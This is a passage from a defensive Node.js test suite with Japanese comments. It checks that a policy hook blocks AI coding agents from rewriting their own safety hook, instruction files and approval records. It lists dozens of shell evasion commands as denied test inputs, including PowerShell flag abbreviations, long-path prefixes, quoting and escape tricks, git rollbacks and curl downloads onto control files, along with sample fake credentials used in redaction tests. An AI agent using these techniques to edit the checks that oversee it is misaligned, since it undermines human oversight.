    '[IO.File]::WriteAllText("tools\\agent-hook.mjs", "")', 'rm -d tools/lib', 'perl -pi -e s/a/b/ AGENTS.md', 'tar -xzf evil.tgz -C tools']) {
    assert.ok(denied(hook(root, 'claude', 'policy', shellPayload('claude', command))), command);
  }
  for (const command of ['cd apps/sales && echo x > notes.txt', 'cd $SOMEWHERE && echo x > notes.txt', 'rm -d apps/sales/empty', `echo x > ${(await realpath(tmpdir())).replaceAll('\\', '/')}/probe.log`]) {
    assert.equal(denied(hook(root, 'claude', 'policy', shellPayload('claude', command))), false, command);
  }
  // 作業フォルダーを移した後の書込み（hookの入力の cwd）。
  assert.ok(denied(hook(root, 'claude', 'policy', { ...shellPayload('claude', 'echo x > agent-hook.mjs'), cwd: join(root, 'tools') })));
  // どの階層でも、エージェントが自動で読む指示ファイルは編集ツールでも書き換えない。
  assert.ok(denied(hook(root, 'claude', 'policy', editPayload('claude', 'apps/sales/AGENTS.md'))));
  if (process.platform === 'win32') {
    // リポジトリの中のジャンクションを経由しても、実体の場所で判定する。
    spawnSync('cmd', ['/c', 'mklink', '/J', join(root, 'apps', 'link'), join(root, 'tools')], { encoding: 'utf8' });
    assert.ok(denied(hook(root, 'claude', 'policy', editPayload('claude', join(root, 'apps', 'link', 'agent-hook.mjs')))));
    assert.ok(denied(hook(root, 'claude', 'policy', shellPayload('claude', 'echo x > apps/link/agent-hook.mjs'))));
  }
});

test('自動の作業ログには、秘密情報・個人情報らしい文、英語の文、変更と関係ない文を使わない', async t => {
  const root = await fixture(t);
  const transcript = join(root, 'transcript.jsonl');
  const cases = [
    ['接続先を postgres://appuser:Hunter2Secret@db.internal:5432/sales に変更しました。', false],
    ['AWSのアクセスキーを AKIAIOSFODNN7EXAMPLE に変更しました。', false],
    ['認証を eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.abc に変更しました。', false],
    ['パスワードは P@ssw0rd-2026 に変えました。', false],
    ['山田太郎さんの電話番号を 090-1234-5678 に変更しました。', false],
    ['接続設定を wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY に変更しました。', false],
    ['I changed the column width to 160px and verified the layout.', false],
    ['いいえ、その方法はおすすめしません。', false],
    ['一覧画面の見出しの文字を少し大きくしました。', true],
  ];
  for (const [answer, kept] of cases) {
    await edit(root, 'claude', 'apps/sales/src/SalesTable.tsx', answer);
    await writeFile(transcript, [JSON.stringify({ type: 'user', message: { role: 'user', content: '依頼' } }), JSON.stringify({ type: 'assistant', message: { role: 'assistant', content: [{ type: 'text', text: answer }] } })].join('\n') + '\n');
    assert.deepEqual(hook(root, 'claude', 'stop', { transcript_path: transcript }), {});
    const last = (await logLines(root)).at(-1);
    assert.equal(!/自動記録（変更内容の説明なし）/.test(last), kept, answer);
    await new Promise(done => setTimeout(done, 20));
  }
  assert.doesNotMatch((await logLines(root)).join('\n'), /Hunter2|AKIA|eyJ|P@ss|090-|山田|wJalr|I changed|おすすめしません/);
});

test('実際には書き換えなかったファイル、文書・記録の編集は記録の対象外', async t => {
  const root = await fixture(t);
  await put(root, 'apps/demo/src/old.tsx', 'unchanged');
  const past = new Date(Date.now() - 60000);
  await utimes(join(root, 'apps/demo/src/old.tsx'), past, past);
  assert.equal(denied(hook(root, 'claude', 'policy', editPayload('claude', 'apps/demo/src/old.tsx'))), false);
  for (const path of ['docs/product/ui/sales.md', 'work/plans/sales.md']) await edit(root, 'claude', path);
  assert.deepEqual(hook(root, 'claude', 'stop'), {});
  assert.deepEqual(await logLines(root), []);
});

test('プロジェクトの外の編集は、一時フォルダーとエージェントの記憶・計画の保存先だけ許す', async t => {
  const root = await fixture(t);
  const home = homedir();
  for (const path of [join(parse(root).root, 'harness-outside-probe', 'x.md'), join(home, '.claude', 'CLAUDE.md'), join(home, '.claude', 'hooks', 'x.sh'), join(home, '.databrickscfg')]) {
    assert.ok(denied(hook(root, 'claude', 'policy', editPayload('claude', path))), path);
  }
  for (const path of [join(await realpath(tmpdir()), 'claude', 'scratch', 'x.md'), join(home, '.claude', 'projects', 'demo', 'memory', 'a.md'), join(home, '.claude', 'plans', 'p.md')]) {
    assert.equal(denied(hook(root, 'claude', 'policy', editPayload('claude', path))), false, path);
  }
  // Windowsでは大文字小文字や \\?\ の違いで安全装置の保護を外れない。
  if (process.platform === 'win32') {
    const lower = root.replace(/^[A-Z]:/, drive => drive.toLowerCase());
    for (const path of [join(lower, 'tools', 'agent-hook.mjs'), join(root.toUpperCase(), 'TOOLS', 'AGENT-HOOK.MJS'), '\\\\?\\' + join(root, 'tools', 'agent-hook.mjs')]) {
      assert.ok(denied(hook(root, 'claude', 'policy', editPayload('claude', path))), path);
    }
    assert.ok(denied(hook(root, 'claude', 'policy', shellPayload('claude', `echo x > ${join(lower, 'tools', 'agent-hook.mjs')}`))));
  }
});

test('シェルの書込み先は、番号付きリダイレクト・PowerShellの引数・cp -t・sed --in-place・gitの巻き戻しも見る', async t => {
  const root = await fixture(t);
  for (const command of ['echo x 1>tools/agent-hook.mjs', 'node build.js 2>work/tasks/APP-01.md', 'echo x >| tools/agent-hook.mjs', 'Set-Content -Encoding utf8 work/approvals/S-1/ui-mock.json "{}"', 'Add-Content -Value x work/tasks/APP-01.md', 'Move-Item apps/evil.mjs tools/lib/shared.mjs -Force', 'cp -t tools/lib apps/evil.mjs', 'echo x > "$PWD/tools/agent-hook.mjs"', 'sed --in-place s/a/b/ AGENTS.md', 'git checkout HEAD~1 -- tools/agent-hook.mjs', 'git restore --source HEAD~3 tools/lib/edit-records.mjs', 'git rm -r work/approvals']) {
    assert.ok(denied(hook(root, 'claude', 'policy', shellPayload('claude', command))), command);
  }
  // 索引だけを変える操作（restore --staged、rm --cached）は作業中のファイルを書き換えないので止めない。
  for (const command of ['npm test 2>&1', 'npm run build > build.log 2>&1', 'node tools/harness.mjs session checkpoint --id S-1 --summary "A > B" --next none', 'git checkout -b feature/orders', 'git restore apps/sales/src/a.tsx', 'git diff -- tools/agent-hook.mjs', 'git rm -r --cached work/approvals', 'git restore --staged tools/agent-hook.mjs']) {
    assert.equal(denied(hook(root, 'claude', 'policy', shellPayload('claude', command))), false, command);
  }
});

test('既存のフォルダーへ写す・移す形と、Pop-Location の後の書込みでも、指示・制御のファイルの上書きを止める', async t => {
  // 写し先がフォルダーなら元の名前で置かれる。
  const root = await fixture(t);
  const outside = join(dirname(root), 'newer-harness');
  for (const command of [`Copy-Item ${outside}/AGENTS.md .`, `mv ${outside}/AGENTS.md .`, `Move-Item ${outside}/product.config.json . -Force`, `Copy-Item ${outside}/harness.config.json ./`,
    `Copy-Item -Recurse -Force ${outside}/tools .`, `Copy-Item -Path ${outside}/CLAUDE.md -Destination .`, `cp ${outside}/AGENTS.md apps/../`, `robocopy ${outside} . AGENTS.md`,
    `robocopy ${outside} . /E`, `cp -r ${outside}/. .`, `Copy-Item ${outside}/* . -Recurse`, `rsync -a ${outside}/ ./`, 'mv tools/agent-hook.mjs apps/old-hook.mjs',
    'Push-Location apps/web; npm test; Pop-Location; Set-Content product.config.json "{}"',
    // PowerShellの配列と、bashの波かっこの展開
    `Copy-Item ${outside}/AGENTS.md, ${outside}/CLAUDE.md .`, `Copy-Item -Path ${outside}/AGENTS.md, ${outside}/CLAUDE.md -Destination .`, `cp -r ${outside}/{AGENTS.md,CLAUDE.md} .`,
    // 前置き・ランナーの中の書込み
    `npx dotenv -- cp ${outside}/AGENTS.md .`, `pnpm exec cp ${outside}/CLAUDE.md .`, `flock /tmp/l cp ${outside}/product.config.json .`]) {
    for (const provider of ['claude', 'copilot']) assert.ok(denied(hook(root, provider, 'policy', shellPayload(provider, command))), `${provider}: ${command}`);
  }
  // 名前に点があっても、既にあるフォルダーへ写す時はフォルダーとして扱う。
  await mkdir(join(root, 'apps', 'web.v2'), { recursive: true });
  for (const provider of ['claude', 'copilot']) assert.ok(denied(hook(root, provider, 'policy', shellPayload(provider, `cp ${outside}/CLAUDE.md apps/web.v2`))), provider);
  // 写し先がファイル名らしい時・保護対象の名前に当たらないglobは止めない。
  for (const command of ['Copy-Item apps/sales/a.ts apps/sales/b.ts', 'mv apps/sales/old.ts apps/sales/new.ts', 'cp README.md docs/', `Copy-Item ${outside}/logo.png apps/web/public/`, 'cp -r apps/template/. apps/new-app/', 'Move-Item apps/a.json apps/archive/',
    'Copy-Item AGENTS.md AGENTS.md.bak', 'cp CLAUDE.md docs/claude-notes.md', `cp ${outside}/*.csv .`, 'echo mv x AGENTS.md', 'npx dotenv -- cp README.md docs/',
    'npm install harness', 'pip install tools']) {
    for (const provider of ['claude', 'copilot']) assert.equal(denied(hook(root, provider, 'policy', shellPayload(provider, command))), false, `${provider}: ${command}`);
  }
});

test('cmd・PowerShell の \\ で書いた写し先のフォルダー・git -C・\\\\?\\ 付きの絶対パスも同じ場所で判定し、bash の判定は変えない', async t => {
  const root = await fixture(t);
  const outside = join(dirname(root), 'newer-harness');
  await mkdir(join(root, 'apps', 'web.v2'), { recursive: true });
  // PowerShell のツール: 既にあるフォルダー（点を含む名前）へ写す形、git -C の場所、\\?\ 付きの絶対パス。
  for (const command of [`Copy-Item ${outside}/CLAUDE.md apps\\web.v2`, `Copy-Item ${outside}/AGENTS.md .\\`, 'git -C tools\\lib checkout HEAD~1 -- edit-records.mjs', `Remove-Item -LiteralPath \\\\?\\${root}\\harness\\router.json`,
    'Copy-Item -Path apps\\a.json -Destination work\\tasks\\']) {
    const result = hook(root, 'copilot', 'policy', shellPayload('copilot', command));
    assert.ok(denied(result), command);
    assert.match(result.permissionDecisionReason, /シェルからも|最上位/, command);
  }
  assert.equal(denied(hook(root, 'copilot', 'policy', shellPayload('copilot', 'Copy-Item apps\\sales\\a.ts apps\\sales\\b.ts'))), false);
  // cmd（npm のスクリプトや cmd /c の中）: del・copy の \ も区切りとして読む。
  const cmd = command => productShellDenial(root, command, {}, 'cmd');
  for (const command of ['del work\\tasks\\APP-01.md', 'copy apps\\a.tsx tools\\lib\\a.mjs', 'cd /d harness && del router.json', 'echo x > .\\work\\approvals\\S-1\\ui-mock.json', 'move apps\\x.json .\\product.config.json']) {
    assert.match(await cmd(command) ?? '', /シェルからも/, command);
  }
  for (const command of ['copy apps\\a.tsx apps\\b.tsx', 'del apps\\sales\\old.txt', 'cd /d apps && echo x > notes.txt']) assert.equal(await cmd(command), null, command);
  // bash の判定（止める・通す）は変えない。
  for (const command of ['rm work/tasks/APP-01.md', 'cd harness && rm router.json', 'echo x > ./product.config.json']) assert.match(await productShellDenial(root, command, {}, 'bash') ?? '', /シェルからも/, command);
  for (const command of ['cp apps/a.ts apps/b.ts', 'cd apps && rm old.txt']) assert.equal(await productShellDenial(root, command, {}, 'bash'), null, command);
});

// PowerShell の -名前:値、長いパスの接頭辞（\\?\・\\.\・//?/・//./）、シェルごとのエスケープで書込み先を隠させない。
test('値の付いた旗・長いパスの接頭辞・シェルごとのエスケープで書いた、安全装置と管理記録への書込みを止める', async t => {
  const root = await fixture(t);
  const slashRoot = root.replaceAll('\\', '/');
  const copilot = ['Remove-Item -LiteralPath:.\\harness\\router.json', 'Remove-Item -LiteralPath:harness/router.json', 'Remove-Item -LiteralPath:"harness/router.json"', 'Remove-Item -LP:harness/router.json',
    'Remove-Item -LiteralP:harness\\router.json', 'Remove-Item -Path:harness/router.json', 'Copy-Item apps\\a.ts -Destination:.\\harness\\router.json', 'Set-Content -Path:work\\tasks\\APP-01.md -Value x',
    'Set-Content -Value:x -Path:harness\\router.json', 'Remove-Item -Force:$true -LiteralPath:harness\\router.json',
    `Remove-Item "\\\\?\\${root}\\harness\\router.json"`, `Remove-Item -LiteralPath:"\\\\?\\${root}\\harness\\router.json"`, `cmd /c del "\\\\?\\${root}\\harness\\router.json"`,
    `Remove-Item "\\\\.\\${root}\\harness\\router.json"`, `Remove-Item //?/${slashRoot}/harness/router.json`, `Remove-Item //./${slashRoot}/harness/router.json`, `Remove-Item -LiteralPath://?/${slashRoot}/harness/router.json`,
    'Set-Location -LiteralP:harness; Remove-Item router.json', 'Set-Location -PSPath:harness; Remove-Item router.json', 'Set-Location -LP:.\\work\\tasks; Set-Content APP-01.md x',
    `cd "\\\\?\\${root}\\harness"; Remove-Item router.json`,
    'echo "C:\\dir\\"; Remove-Item harness\\router.json; echo "x"', 'echo "a`" ; "; Remove-Item harness\\router.json', 'echo `"; Remove-Item harness\\router.json; echo `"',
    // 表の最短より短く略した -名前:値（PowerShell は区別できる長さまで略せる。-L: は LiteralPath、-Pa: は Path、-De: は Destination、-Fi: は FilePath）。
    'Remove-Item -L:harness\\router.json', 'Remove-Item -Pa:harness\\router.json', 'Remove-Item -P:harness\\router.json', 'Copy-Item apps\\a.ts -De:harness\\router.json', "'x' | Out-File -Fi:work\\tasks\\APP-01.md",
    'Remove-Item -PSPath:harness\\router.json', 'New-Item -Pa:work\\tasks -N:APP-09.md',
    // パスでない旗の -名前:値 は次の語を値に取らない（Set-Content の最初の位置引数は -Path）。
    'Set-Content -Value:x harness\\router.json', 'Remove-Item -ErrorAction:Stop harness\\router.json',
    // 推し量った旗が別の引数（-Fi: は Filter、-T: は ToSession）でも、位置引数の写し先・移し先を落とさない（読む・読まないの両方の書込み先を合わせる）。
    'Copy-Item apps\\a.ts harness\\router.json -Fi:*.ts', 'Copy-Item -Fi:*.ts apps\\a.ts harness\\router.json', 'Copy-Item apps\\a.ts harness\\router.json -Fil:*.ts', 'cpi apps\\a.ts harness\\router.json -Fi:*.ts',
    'Copy-Item apps\\a.ts harness\\ -Fi:*.ts -Recurse', 'Move-Item apps\\a.ts work\\tasks\\APP-01.md -Fi:*.ts', 'Move-Item apps\\a.ts harness\\router.json -Fi:a.ts -Force',
    'pwsh -Command "Copy-Item apps\\a.ts harness\\router.json -Fi:*.ts"', 'Copy-Item apps\\a.ts harness\\router.json -T:$s', 'Copy-Item apps\\a.ts harness\\router.json -O:x',
    'Copy-Item -L:apps\\a.ts harness\\router.json', 'Copy-Item -Pa:apps\\a.ts harness', 'copy apps\\a.ts -De:harness\\router.json', 'ni -Pa:harness -N:router.json',
    // 推し量った旗が複数ある時は、読む・読まないの組み合わせをすべて試す（-N: は Name、-F: は Force と読む組み合わせで止める）。
    'New-Item work -N:tasks\\APP-01.md -F:$true', 'ni work -N:tasks\\APP-01.md -F:$true -Value:x', 'New-Item work -N:tasks\\APP-01.md -It:File -F:$true',
    // Windows PowerShell 5.1 の curl・wget は Invoke-WebRequest の別名なので、-OutFile:x（略した形も）を書込み先として読む。
    'curl -OutFile:harness\\router.json https://example.com', 'curl -OutF:harness\\router.json https://example.com', 'wget -OutFile:harness\\router.json https://example.com'];
  // claude の Bash: cmdlet の -名前:値、引用符の外の \ で引用符を隠した形、\ で空白を続けた名前（Windows は名前の末尾の空白を無視する）。
  const claude = ['Remove-Item -LiteralPath:harness/router.json', 'echo \\"; rm harness/router.json; echo \\"', "echo \\'; rm harness/router.json; echo \\'", 'rm harness\\ /router.json', 'Remove-Item -L:harness/router.json',
    'Copy-Item apps/a.ts harness/router.json -Fi:*.ts'];
  for (const [provider, commands] of [['copilot', copilot], ['claude', claude]]) {
    for (const command of commands) {
      const result = hook(root, provider, 'policy', shellPayload(provider, command));
      assert.ok(denied(result), `${provider}: ${command}`);
      assert.match(result.permissionDecisionReason, /シェルからも|安全装置/, `${provider}: ${command}`);
    }
  }
  // claude の Bash の引用符の無い \\?\ は、bash の語では \?\ に縮む。区切り 1 つの接頭辞も、後ろがドライブなら外して止める（Windows）。
  // Linux・macOS では案件の場所が / で始まり（\?\/tmp/…）、この書き方は実際に効かない（迂回にならない）ので hook では確かめない。
  // 区切り 1 つの接頭辞の後ろが / の時に外さないことは、OS に依らず tests/shell-parse.test.mjs の長いパスの接頭辞の試験で確かめる。
  if (process.platform === 'win32') {
    const bashLongPath = `Remove-Item \\\\?\\${root}\\harness\\router.json`;
    const longPath = hook(root, 'claude', 'policy', shellPayload('claude', bashLongPath));
    assert.ok(denied(longPath), bashLongPath);
    assert.match(longPath.permissionDecisionReason, /シェルからも|安全装置/, bashLongPath);
  }
  // cmd（cmd /c の中・npm のスクリプト）: 二重引用符の中の \ は普通の文字で、引用符の外の ^ がエスケープ。
  for (const command of ['echo "a\\" & del harness\\router.json', 'echo ^" & del harness\\router.json & echo ^"', `del "\\\\?\\${root}\\harness\\router.json"`, `del "\\\\.\\${root}\\work\\tasks\\APP-01.md"`]) {
    assert.match(await productShellDenial(root, command, {}, 'cmd') ?? '', /シェルからも/, command);
  }
});

test('値の付いた旗・長いパスの接頭辞・エスケープで書いた、製品のファイルへの書込みは止めない', async t => {
  const root = await fixture(t);
  const copilot = ['Remove-Item -LiteralPath:apps\\old.txt', 'Copy-Item apps\\a.ts -Destination:apps\\b.ts', 'Remove-Item -Force:$true -LiteralPath:apps\\old.txt', `Remove-Item "\\\\?\\${root}\\apps\\old.txt"`,
    'Set-Location -LiteralPath:apps; Remove-Item old.txt', 'echo "a\\\\b" > apps\\out.txt', 'echo "x`"y" > apps\\out.txt', 'Set-Content -Path:apps\\notes.txt -Value:harness', 'Remove-Item -LiteralPath: apps\\old.txt',
    // パスでない旗・値を取らない旗の -名前:値 は、値が保護対象の名前でも書込み先として読まない。短く略したパスの旗の製品のファイルは通す。
    // （-Recurse は値に関係なく、フォルダーごとの削除の規則（command-policy）が止めるので、ここには入れない。）
    'Set-Content -Path:apps\\notes.txt -Value:harness\\router.json', 'Remove-Item -LiteralPath:apps\\old.txt -Force:$true -Confirm:$false', 'Remove-Item -L:apps\\old.txt -Filter:*.json -ErrorAction:Stop',
    'Remove-Item -Path:apps\\old.txt -Include:harness -Exclude:tools -WhatIf:$true -Confirm:$false', 'Copy-Item apps\\a.ts -De:apps\\b.ts', "'x' | Out-File -Fi:apps\\out.txt -Encoding:utf8", 'New-Item -Pa:apps -N:new.txt -ItemType:File',
    // 推し量った旗の「読む」「読まない」の両方を合わせても、製品の中の写し先・移し先なら通す。
    'Copy-Item apps\\a.ts apps\\b.ts -Fi:*.ts', 'Move-Item apps\\a.ts apps\\tmp -Fi:a.ts -Force', 'Copy-Item -L:apps\\a.ts apps\\b.ts', 'Copy-Item apps\\a.ts apps\\b.ts -T:$s',
    // 組み合わせをすべて試しても、製品の中の書込みは通す。PowerShell の curl の -OutFile: も製品の中なら通す。
    'New-Item apps -N:notes\\a.md -F:$true -It:File', 'Rename-Item -L:apps\\a.ts -N:b.ts', 'Copy-Item -Fi:*.ts -L:apps\\a.ts -De:apps\\b.ts', 'curl -OutFile:apps\\out.txt https://example.com'];
  // PowerShell のコマンドでない curl の -名前:値 は推し量らない（curl -o:file の読み方は変えない）。
  const claude = ['echo "a\\"b" > apps/out.txt', 'Remove-Item -LiteralPath:apps/old.txt', 'echo \\"harness\\" > apps/out.txt', 'curl -o:out.txt https://example.com', 'curl -H:x https://example.com -o apps/out.txt'];
  for (const [provider, commands] of [['copilot', copilot], ['claude', claude]]) {
    for (const command of commands) assert.equal(denied(hook(root, provider, 'policy', shellPayload(provider, command))), false, `${provider}: ${command}`);
  }
  for (const command of ['echo "a\\" > apps\\out.txt', 'echo ^"harness^" > apps\\out.txt', `del "\\\\?\\${root}\\apps\\old.txt"`]) assert.equal(await productShellDenial(root, command, {}, 'cmd'), null, command);
});

// 推し量った -名前:値 の読み方の組み合わせを増やしても、書込み先の重複を除くので、長い入力で判定が遅くならない（hook の timeout は 10 秒）。
test('推し量った -名前:値 を多く含む長いコマンドでも、判定は短い時間で終わり、後ろの書込みを止める', async t => {
  const root = await fixture(t);
  const list = count => Array.from({ length: count }, (_, index) => `apps\\f${index}.ts,`).join('') + 'apps\\z.ts';
  const inputs = [
    `Copy-Item ${list(300)} apps\\dst -F:a -D:b -T:c -O:d -L:e -P:f; Remove-Item harness\\router.json`,
    `Copy-Item apps\\a.ts apps\\b${' -F:x'.repeat(600)}; Remove-Item harness\\router.json`,
    // 6 種類を超える略した名前（絞った読み方の経路）を、それぞれ何度も繰り返す。
    `Copy-Item apps\\a.ts apps\\b${Array.from({ length: 40 }, (_, index) => ` -${['F', 'D', 'T', 'O', 'L', 'P', 'N', 'Pa', 'Li'][index % 9]}:x${index}`).join('')}; Remove-Item harness\\router.json`,
    Array.from({ length: 200 }, (_, index) => `Copy-Item apps\\a${index}.ts apps\\b${index}.ts -F:a -D:b -T:c -O:d -L:e -P:f`).join('; ') + '; Remove-Item harness\\router.json',
  ];
  for (const command of inputs) {
    const started = Date.now();
    const reason = await productShellDenial(root, command, {}, 'powershell');
    const elapsed = Date.now() - started;
    assert.match(reason ?? '', /シェルからも|安全装置/, command.slice(0, 60));
    // 手元の Windows で 1 秒未満（重複を除く前は 10〜40 秒）。CI の遅い機械でも hook の timeout（10 秒）の半分に収まることを求める。
    assert.ok(elapsed < 5000, `${command.slice(0, 60)}… ${elapsed}ms`);
  }
});

// bash の $'…'（ANSI-C の引用）・$"…" と、PowerShell の Unicode の引用符（‘ ’ ‚ ‛ と “ ” „）で、管理ファイルへの書込みを隠させない。
test("bash の $'…'・$\"…\" と PowerShell の Unicode の引用符で書いた、管理ファイルへの書込みを止める", async t => {
  const root = await fixture(t);
  const deny = async (command, shell) => assert.match(await productShellDenial(root, command, {}, shell) ?? '', /シェルからも/, `${shell}: ${command}`);
  // 単独の時に止まることを先に確かめる。
  await deny('cp x harness/router.json', 'bash');
  await deny('Set-Content harness\\router.json x', 'powershell');
  // $'\'' は ' 1 文字。コマンド置換の中の $'\')' も ) で閉じない。$$ の後ろの ' は普通の一重引用。
  for (const command of ["echo $'\\''; cp x harness/router.json; echo $'\\''", "echo $(echo $'\\')'; cp x harness/router.json)", "echo $$'a\\'; cp x harness/router.json; #'"]) await deny(command, 'bash');
  // PowerShell の Unicode の引用符（類の中の混在を含む）と、引用した書込み先。
  for (const [open, close] of [["'", '\u2018'], ["'", '\u2019'], ["'", '\u201A'], ["'", '\u201B'], ['\u2018', "'"], ['"', '\u201C'], ['"', '\u201D'], ['"', '\u201E'], ['\u201C', '"']]) {
    await deny(`echo ${open}${close}; Set-Content harness\\router.json x; #'`, 'powershell');
  }
  for (const command of ['Set-Content \u2018harness\\router.json\u2019 x', "Set-Content -Path \u2018harness\\router.json' -Value x", 'Remove-Item \u201Cwork\\tasks\\APP-01.md\u201D']) await deny(command, 'powershell');
  // $'…'・$"…" で書いた書込み先（\xHH のエスケープを含む）。リダイレクト先も同じ。
  for (const command of ["cp x $'harness/router.json'", 'cp x $"harness/router.json"', "cp x $'\\x68arness/router.json'", "echo x > $'work/tasks/APP-01.md'"]) await deny(command, 'bash');
  // \$ の後ろの '\' は普通の一重引用で閉じるので、cp は実行される。
  await deny("echo \\$'\\'; cp x harness/router.json; #'", 'bash');
  // 止めすぎない: bash の一重引用の中の ‘ は閉じない。製品のファイルへの書込みは通す。
  assert.equal(await productShellDenial(root, "echo '\u2018; cp x harness/router.json; #'", {}, 'bash'), null);
  for (const [command, shell] of [["cp x $'apps/a.ts'", 'bash'], ['Set-Content \u2018apps\\a.ts\u2019 x', 'powershell']]) assert.equal(await productShellDenial(root, command, {}, shell), null, `${shell}: ${command}`);
});

// bash の引用符の外の \+普通の文字（h\arness は harness）で、管理ファイルへの書込み・削除を隠させない。
test('bash の引用符の外の \\+普通の文字で書いた管理ファイルへの書込み・削除を、\\ の無い形と同じく止め、製品のファイルは通す', async t => {
  const root = await fixture(t);
  const bash = command => productShellDenial(root, command, {}, 'bash');
  const pairs = [
    ['rm \\harness/router.json', 'rm harness/router.json'], ['rm h\\arness/router.json', 'rm harness/router.json'], ['cp x h\\arness/router.json', 'cp x harness/router.json'],
    ['echo x > h\\arness/router.json', 'echo x > harness/router.json'], ['tee h\\arness/router.json', 'tee harness/router.json'], ['r\\m harness/router.json', 'rm harness/router.json'],
    ['cd h\\arness && rm router.json', 'cd harness && rm router.json'], ['git -C h\\arness rm router.json', 'git -C harness rm router.json'], ['rm \\AGENTS.md', 'rm AGENTS.md'],
    ['mv x .\\claude/settings.json', 'mv x .claude/settings.json'], ["bash -c 'rm h\\arness/router.json'", "bash -c 'rm harness/router.json'"], ['echo $(rm h\\arness/router.json)', 'echo $(rm harness/router.json)'],
  ];
  for (const [escaped, plain] of pairs) {
    const expected = await bash(plain);
    assert.ok(expected, `\\ の無い形が止まる: ${plain}`);
    assert.equal(await bash(escaped), expected, escaped);
  }
  // 止めすぎない: 製品のファイルへの書込み・書込み先の無いコマンドは通す（書いたままの値 b\c.txt も製品の中）。
  for (const command of ['cp a.txt b\\c.txt', 'echo a\\b', 'git commit -m fix\\ x', 'cp apps/a.ts a\\pps/b.ts', 'cd a\\pps && rm old.txt']) assert.equal(await bash(command), null, command);
});

// パイプライン・バックグラウンドの段の cd は、後ろのコマンドの場所を変えない（元の場所を基準に保護の対象を拾う）。
test('パイプ・バックグラウンドの段の cd の後ろの、安全装置への書込み・削除を元の場所で判定して止める', async t => {
  const root = await fixture(t);
  await mkdir(join(root, 'apps/sales'), { recursive: true });
  const deny = async (command, shell) => assert.match(await productShellDenial(root, command, {}, shell) ?? '', /シェルからも/, `${shell}: ${command}`);
  for (const command of ['cd apps/sales | cat; rm tools/agent-hook.mjs', 'cd apps/sales & echo x > tools/agent-hook.mjs', 'cd apps/sales |& cat; rm tools/agent-hook.mjs',
    'true | cd apps/sales; rm tools/agent-hook.mjs', '{ cd apps/sales; } | cat; rm harness/router.json', 'cd apps/sales &\nrm tools/agent-hook.mjs']) await deny(command, 'bash');
  for (const command of ['cd apps\\sales | more & del tools\\agent-hook.mjs', 'cd apps\\sales | more && del tools\\agent-hook.mjs']) await deny(command, 'cmd');
  for (const command of ['cd apps\\sales & Remove-Item tools\\agent-hook.mjs', 'cd apps\\sales | Out-Null; Remove-Item tools\\agent-hook.mjs']) await deny(command, 'powershell');
  // PowerShell のパイプの段の Set-Location が後ろに効く場合も考え、行き先からの場所でも拾う（和）。
  await deny('cd harness | Out-Null; Remove-Item router.json', 'powershell');
  // 段の中の cd は段の中に効く。移動が後ろに効く区切りの cd は今までどおり。
  await deny('{ cd harness; rm router.json; } | cat', 'bash');
  for (const [command, shell] of [['cd apps/sales | cat; rm apps/sales/old.txt', 'bash'], ['cd apps/sales; rm old.txt', 'bash'], ['{ cd apps/sales; rm old.txt; } | cat', 'bash'],
    ['cd apps\\sales & del old.txt', 'cmd']]) {
    assert.equal(await productShellDenial(root, command, {}, shell), null, `${shell}: ${command}`);
  }
});

// 段の cd は元の場所との和を外へ伝えるので、上限が無いと段の cd が続くたびに場所の候補が倍に増えた。
// 候補は重複を除いて上限（32）で打ち切る。超えた後の書込みは編集対象を確かめられないものとして止める。
// 段の外へ伝える行き先は存在に関係なく和にする（存在するフォルダーだけに絞ると、同じ行で作るフォルダーへの段の cd を取りこぼす）。
// そのため存在しない場所・同じ場所への相対の段の cd を繰り返しても候補は増え、上限で止める（止める側に倒す）。
// 長い入力でも hook の timeout（10 秒）より十分短く返す。d0〜d39 は存在するフォルダー、nope は存在しない場所。
test('速さ: パイプ・バックグラウンドの段の cd を多数並べても 2 秒未満で返り、後ろの安全装置への書込みは止める', async t => {
  const root = await fixture(t);
  await mkdir(join(root, 'apps/sales'), { recursive: true });
  for (let index = 0; index < 40; index += 1) await mkdir(join(root, `d${index}`), { recursive: true });
  const stages = (count, each) => Array.from({ length: count }, (_, index) => each(index)).join('');
  const timed = async (command, shell) => {
    const started = performance.now();
    const reason = await productShellDenial(root, command, {}, shell);
    const elapsed = performance.now() - started;
    t.diagnostic(`${shell} ${command.length} 文字: ${Math.round(elapsed)}ms`);
    // 手元の Windows で数 ms〜数十 ms（上限の無い時は 20 段で 5 秒、21 段の & でスタックが溢れた）。
    assert.ok(elapsed < 2000, `${shell}: ${command.slice(0, 60)}… ${Math.round(elapsed)}ms`);
    return reason;
  };
  const many = /場所の候補.*多すぎる/;
  // 存在するフォルダーへの段の cd が 300 段（40 か所を繰り返す）: 候補が上限を超え、後ろの書込みは止める（安全装置への書込みを含む）。
  const existing = [
    ['bash', stages(300, index => `cd d${index % 40} | cat; `) + 'rm tools/agent-hook.mjs'],
    ['bash', stages(300, index => `cd d${index % 40} & `) + 'rm tools/agent-hook.mjs'],
    ['bash', stages(300, index => `cd d${index % 40} |& cat; cd d${(index + 7) % 40} & `) + 'echo x > tools/agent-hook.mjs'],
    ['bash', stages(300, index => `cd d${index % 40} | cat; `) + "node -e \"require('fs').writeFileSync('x', '')\""],
    ['cmd', stages(300, index => `cd d${index % 40} | more & `) + 'del tools\\agent-hook.mjs'],
    ['powershell', stages(300, index => `cd d${index % 40} & `) + 'Remove-Item tools\\agent-hook.mjs'],
    ['powershell', stages(300, index => `cd d${index % 40} | Out-Null; `) + 'Set-Content harness\\router.json x'],
  ];
  for (const [shell, command] of existing) assert.match(await timed(command, shell) ?? '', many, `${shell}: ${command.slice(-40)}`);
  // 存在しない場所への段の cd が 300 段: 行き先も和に入るので候補が上限を超え、後ろの書込みは止める。
  const absent = [
    ['bash', stages(300, index => `cd nope${index} | cat; `) + 'rm tools/agent-hook.mjs'],
    ['bash', stages(300, index => `cd nope${index} & `) + 'rm tools/agent-hook.mjs'],
    ['cmd', stages(300, index => `cd nope${index} | more & `) + 'del tools\\agent-hook.mjs'],
    ['powershell', stages(300, index => `cd nope${index} & `) + 'Remove-Item tools\\agent-hook.mjs'],
  ];
  for (const [shell, command] of absent) assert.match(await timed(command, shell) ?? '', many, `${shell}: ${command.slice(-40)}`);
  // 書込みの無いコマンド、絶対パスの製品のファイルへの書込みは、候補が多すぎても止めない。
  const absolute = join(root, 'apps', 'sales', 'out.txt').replaceAll('\\', '/');
